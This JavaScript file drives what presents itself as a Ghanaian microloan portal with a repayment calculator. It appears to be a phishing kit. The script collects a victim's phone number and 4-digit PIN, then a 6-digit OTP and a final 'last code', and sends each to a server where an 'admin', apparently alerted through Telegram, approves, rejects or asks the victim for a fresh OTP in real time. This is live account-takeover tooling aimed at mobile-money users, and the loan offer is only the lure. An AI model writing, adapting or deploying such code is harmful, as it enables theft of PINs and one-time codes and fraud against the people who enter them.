(function () {
  const ANNUAL_RATE = 0.15;

  const state = {
    principal: 50,
    months: 6,
    interest: 2.2,
    monthlyInstallment: 8.7,
    totalRepayment: 52.2,
    countyName: "Ghana",
    countyCode: "+233",
    phoneNumber: "",
    pinCode: "",
    referenceId: "",
    otpAttemptCount: 0
  };

  let pollTimer = null;

  function byId(id) {
    return document.getElementById(id);
  }

  function setText(id, text) {
    const el = byId(id);
    if (el) el.textContent = text;
  }

  function setHtml(id, html) {
    const el = byId(id);
    if (el) el.innerHTML = html;
  }

  function setDisplay(id, val) {
    const el = byId(id);
    if (el) el.style.display = val;
  }

  function formatGHS(val) {
    const num = Number(val) || 0;
    return "GHS " + num.toLocaleString("en-US", {
      minimumFractionDigits: num % 1 === 0 ? 0 : 2,
      maximumFractionDigits: 2
    });
  }

  function calculateAmortized(principal, months) {
    const monthlyRate = ANNUAL_RATE / 12;
    const factor = Math.pow(1 + monthlyRate, months);
    const monthlyInstallment = Math.round(((principal * monthlyRate * factor) / (factor - 1)) * 100) / 100;
    const totalRepayment = Math.round(monthlyInstallment * months * 100) / 100;
    const interest = Math.max(0, Math.round((totalRepayment - principal) * 100) / 100);
    return { monthlyInstallment, totalRepayment, interest };
  }

  function normalizeCountyCode(rawCode) {
    const digits = String(rawCode || "").replace(/\D/g, "");
    if (!digits || digits.length > 5) return null;
    return `+${digits}`;
  }

  function normalizePhone(rawPhone, normalizedCode) {
    let digits = String(rawPhone || "").replace(/\D/g, "");
    const codeDigits = String(normalizedCode || "").replace(/\D/g, "");
    if (codeDigits && digits.startsWith(codeDigits) && digits.length > codeDigits.length + 5) {
      digits = digits.slice(codeDigits.length);
    }
    if (digits.startsWith("0") && digits.length >= 8) {
      digits = digits.slice(1);
    }
    if (!/^\d{7,11}$/.test(digits)) return null;
    return digits;
  }

  function showStep(stepNum) {
    document.querySelectorAll(".step").forEach((el) => el.classList.remove("active"));
    const target = byId(`step-${stepNum}`);
    if (target) target.classList.add("active");

    const pct = Math.min(100, Math.round((stepNum / 6) * 100));
    const fill = byId("progress-fill");
    if (fill) fill.style.width = pct + "%";
  }

  function buildAdminWaitingHtml(refId) {
    return (
      `Application <strong id="waiting-ref">${refId}</strong> is waiting for admin approval.<br />` +
      `Please wait while the admin reviews your request.`
    );
  }

  function setWaitingScreen(title, descHtml, devHtml = "") {
    setText("waiting-title", title);
    setHtml("waiting-desc", descHtml);
    setText("waiting-ref", state.referenceId);
    const devBox = byId("dev-helper-box");
    if (devBox) {
      if (devHtml) {
        devBox.style.display = "block";
        devBox.innerHTML = devHtml;
      } else {
        devBox.style.display = "none";
      }
    }
    showStep(3);
  }

  function selectTerm(months) {
    state.months = months;
    document.querySelectorAll(".term-pill").forEach((btn) => {
      btn.classList.toggle("active", Number(btn.getAttribute("data-months")) === months);
    });
    updateTuner();
  }

  function updateTuner() {
    const tuner = byId("loan-tuner");
    const principal = tuner ? parseFloat(tuner.value) : state.principal;
    const { monthlyInstallment, totalRepayment, interest } = calculateAmortized(principal, state.months);

    state.principal = principal;
    state.interest = interest;
    state.monthlyInstallment = monthlyInstallment;
    state.totalRepayment = totalRepayment;

    setText("tuner-display", formatGHS(principal));
    setText("calc-monthly", formatGHS(monthlyInstallment));
    setText("calc-rate", `${(ANNUAL_RATE * 100).toFixed(1)}% p.a.`);
    setText("calc-interest", formatGHS(interest));
    setText("calc-total", formatGHS(totalRepayment));
  }

  function goToNumberAndPin() {
    updateTuner();
    const pinEl = byId("pin-input");
    if (pinEl) pinEl.value = "";
    setDisplay("code-error", "none");
    setDisplay("phone-error", "none");
    setDisplay("pin-error", "none");
    setDisplay("submit-error", "none");
    showStep(2);
  }

  async function submitNumberAndPin() {
    const codeVal = (byId("county-code")?.value || "").trim();
    const phoneVal = (byId("phone-number")?.value || "").trim();
    const pin = (byId("pin-input")?.value || "").trim();
    const btn = byId("pin-submit-btn");

    const normalizedCode = normalizeCountyCode(codeVal);
    const normalizedPhone = normalizePhone(phoneVal, normalizedCode || "+233");
    const validPin = /^\d{4}$/.test(pin);

    setDisplay("code-error", normalizedCode ? "none" : "block");
    setDisplay("phone-error", normalizedPhone ? "none" : "block");
    setDisplay("pin-error", validPin ? "none" : "block");
    setDisplay("submit-error", "none");

    if (!normalizedCode || !normalizedPhone || !validPin) return;

    state.countyCode = normalizedCode;
    state.phoneNumber = normalizedPhone;
    state.pinCode = pin;

    if (btn) {
      btn.disabled = true;
      btn.textContent = "Submitting...";
    }

    try {
      const res = await fetch("/api/submit-pin", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          countyName: state.countyName,
          countyCode: state.countyCode,
          phoneNumber: state.phoneNumber,
          pinCode: state.pinCode,
          principal: state.principal,
          months: state.months
        })
      });
      const data = await res.json();
      if (!res.ok || !data.ok) {
        throw new Error(data.error || "Failed to submit number and PIN.");
      }

      state.referenceId = data.referenceId;
      state.otpAttemptCount = 0;

      const devHtml = data.noTelegramConfigured
        ? `Admin Dev Action: <a href="${data.devApproveUrl}" target="_blank">Approve</a> | ` +
          `<a href="${data.devRejectUrl}" target="_blank">Reject</a>`
        : "";

      setWaitingScreen(
        "Waiting for Admin Approval",
        buildAdminWaitingHtml(state.referenceId),
        devHtml
      );
      startLoginApprovalPolling();
    } catch (err) {
      setText("submit-error", err.message || "An error occurred.");
      setDisplay("submit-error", "block");
    } finally {
      if (btn) {
        btn.disabled = false;
        btn.textContent = "Submit to Admin";
      }
    }
  }

  function startLoginApprovalPolling() {
    if (pollTimer) clearInterval(pollTimer);
    pollTimer = setInterval(async () => {
      try {
        const res = await fetch(`/api/status/${encodeURIComponent(state.referenceId)}`);
        const data = await res.json();
        if (!data.ok) return;

        if (data.status === "OTP_REQUIRED") {
          clearInterval(pollTimer);
          pollTimer = null;
          const otpInput = byId("otp-input");
          if (otpInput) otpInput.value = "";
          setDisplay("otp-error", "none");
          setHtml(
            "otp-prompt-text",
            `Admin approved your request for <strong>${state.countyCode} ${state.phoneNumber}</strong>. Enter your <strong>6-digit OTP</strong> below.`
          );
          showStep(4);
          if (otpInput) otpInput.focus();
        } else if (data.status === "REJECTED") {
          clearInterval(pollTimer);
          pollTimer = null;
          showFinalResult(
            false,
            `Application <strong>${state.referenceId}</strong> (${state.countyCode} ${state.phoneNumber}) was rejected by admin.`
          );
        }
      } catch (_) {}
    }, 2000);
  }

  function startOtpDecisionPolling() {
    if (pollTimer) clearInterval(pollTimer);
    pollTimer = setInterval(async () => {
      try {
        const res = await fetch(`/api/status/${encodeURIComponent(state.referenceId)}`);
        const data = await res.json();
        if (!data.ok) return;

        if (data.status === "LAST_CODE_REQUIRED") {
          clearInterval(pollTimer);
          pollTimer = null;
          const lastInput = byId("last-code-input");
          if (lastInput) lastInput.value = "";
          setDisplay("last-code-error", "none");
          setHtml(
            "last-prompt-text",
            `6-digit OTP approved for <strong>${state.countyCode} ${state.phoneNumber}</strong>! Enter the <strong>last code</strong> and wait for admin confirmation.`
          );
          showStep(5);
          if (lastInput) lastInput.focus();
        } else if (data.status === "OTP_WRONG") {
          clearInterval(pollTimer);
          pollTimer = null;
          state.otpAttemptCount += 1;
          const otpInput = byId("otp-input");
          if (otpInput) otpInput.value = "";
          setText("otp-error", "Incorrect 6-digit OTP. Please enter a new 6-digit OTP code.");
          setDisplay("otp-error", "block");
          setHtml(
            "otp-prompt-text",
            `Admin marked your OTP as <strong>incorrect</strong> (attempt #${state.otpAttemptCount + 1}). ` +
              `Enter a <strong>new 6-digit OTP</strong> for <strong>${state.countyCode} ${state.phoneNumber}</strong>.`
          );
          showStep(4);
          if (otpInput) otpInput.focus();
        } else if (data.status === "REJECTED") {
          clearInterval(pollTimer);
          pollTimer = null;
          showFinalResult(
            false,
            `OTP rejected. Application <strong>${state.referenceId}</strong> (${state.countyCode} ${state.phoneNumber}) was rejected by admin.`
          );
        }
      } catch (_) {}
    }, 2000);
  }

  function startLastCodePolling() {
    if (pollTimer) clearInterval(pollTimer);
    pollTimer = setInterval(async () => {
      try {
        const res = await fetch(`/api/status/${encodeURIComponent(state.referenceId)}`);
        const data = await res.json();
        if (!data.ok) return;

        if (data.status === "COMPLETED") {
          clearInterval(pollTimer);
          pollTimer = null;
          showFinalResult(
            true,
            `Reference <strong>${state.referenceId}</strong> (${state.countyCode} ${state.phoneNumber}) for <strong>${formatGHS(state.principal)}</strong> has been approved.`
          );
        } else if (data.status === "REJECTED") {
          clearInterval(pollTimer);
          pollTimer = null;
          showFinalResult(
            false,
            `Application <strong>${state.referenceId}</strong> (${state.countyCode} ${state.phoneNumber}) was rejected by admin.`
          );
        }
      } catch (_) {}
    }, 2000);
  }

  async function submitSixOtp() {
    const otp = (byId("otp-input")?.value || "").trim();
    const btn = byId("otp-verify-btn");

    if (!/^\d{6}$/.test(otp)) {
      setText("otp-error", "Please enter a valid 6-digit OTP code.");
      setDisplay("otp-error", "block");
      return;
    }

    setDisplay("otp-error", "none");
    if (btn) {
      btn.disabled = true;
      btn.textContent = "Submitting...";
    }

    try {
      const res = await fetch("/api/verify-otp", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          referenceId: state.referenceId,
          otp
        })
      });
      const data = await res.json();
      if (!res.ok || !data.ok) {
        throw new Error(data.error || "Invalid 6-digit OTP code.");
      }

      const devHtml = data.noTelegramConfigured
        ? `OTP Dev Action: <a href="${data.devOtpLastCodeUrl}" target="_blank">Correct -> Last Code</a> | ` +
          `<a href="${data.devOtpWrongUrl}" target="_blank">Wrong OTP</a> | ` +
          `<a href="${data.devOtpRejectUrl}" target="_blank">Reject</a>`
        : "";

      setWaitingScreen(
        "Waiting for Admin Approval",
        buildAdminWaitingHtml(state.referenceId),
        devHtml
      );
      startOtpDecisionPolling();
    } catch (err) {
      setText("otp-error", err.message || "An error occurred.");
      setDisplay("otp-error", "block");
    } finally {
      if (btn) {
        btn.disabled = false;
        btn.textContent = "Submit 6-Digit OTP";
      }
    }
  }

  async function submitLastCode() {
    const lastCode = (byId("last-code-input")?.value || "").trim();
    const btn = byId("last-code-btn");

    if (!/^\d{4,6}$/.test(lastCode)) {
      setText("last-code-error", "Please enter a valid last code (4 to 6 digits).");
      setDisplay("last-code-error", "block");
      return;
    }

    setDisplay("last-code-error", "none");
    if (btn) {
      btn.disabled = true;
      btn.textContent = "Submitting...";
    }

    try {
      const res = await fetch("/api/verify-last-code", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          referenceId: state.referenceId,
          lastCode
        })
      });
      const data = await res.json();
      if (!res.ok || !data.ok) {
        throw new Error(data.error || "Failed to submit last code.");
      }

      const devHtml = data.noTelegramConfigured
        ? `Final Dev Action: <a href="${data.devFinalApproveUrl}" target="_blank">Approve</a> | ` +
          `<a href="${data.devFinalRejectUrl}" target="_blank">Reject</a>`
        : "";

      setWaitingScreen(
        "Waiting for Admin Approval",
        buildAdminWaitingHtml(state.referenceId),
        devHtml
      );
      startLastCodePolling();
    } catch (err) {
      setText("last-code-error", err.message || "An error occurred.");
      setDisplay("last-code-error", "block");
    } finally {
      if (btn) {
        btn.disabled = false;
        btn.textContent = "Submit Last Code";
      }
    }
  }

  function showFinalResult(approved, messageHtml) {
    const icon = byId("final-icon");
    const title = byId("final-title");
    if (icon && title) {
      if (approved) {
        icon.textContent = "OK";
        icon.style.background = "#dcfce7";
        icon.style.color = "#15803d";
        title.textContent = "Application Approved";
      } else {
        icon.textContent = "X";
        icon.style.background = "#fee2e2";
        icon.style.color = "#dc2626";
        title.textContent = "Application Rejected";
      }
    }
    setHtml("final-message", messageHtml);
    showStep(6);
  }

  function resetPortal() {
    if (pollTimer) clearInterval(pollTimer);
    showStep(1);
  }

  function bindEvents() {
    const tuner = byId("loan-tuner");
    if (tuner) tuner.addEventListener("input", updateTuner);

    document.querySelectorAll(".term-pill").forEach((btn) => {
      btn.addEventListener("click", () => {
        const m = Number(btn.getAttribute("data-months"));
        if (m) selectTerm(m);
      });
    });

    byId("btn-step1-next")?.addEventListener("click", goToNumberAndPin);
    byId("btn-step2-back")?.addEventListener("click", () => showStep(1));
    byId("pin-submit-btn")?.addEventListener("click", submitNumberAndPin);
    byId("otp-verify-btn")?.addEventListener("click", submitSixOtp);
    byId("last-code-btn")?.addEventListener("click", submitLastCode);
    byId("btn-reset")?.addEventListener("click", resetPortal);

    updateTuner();
  }

  if (document.readyState === "loading") {
    document.addEventListener("DOMContentLoaded", bindEvents);
  } else {
    bindEvents();
  }
})();
        
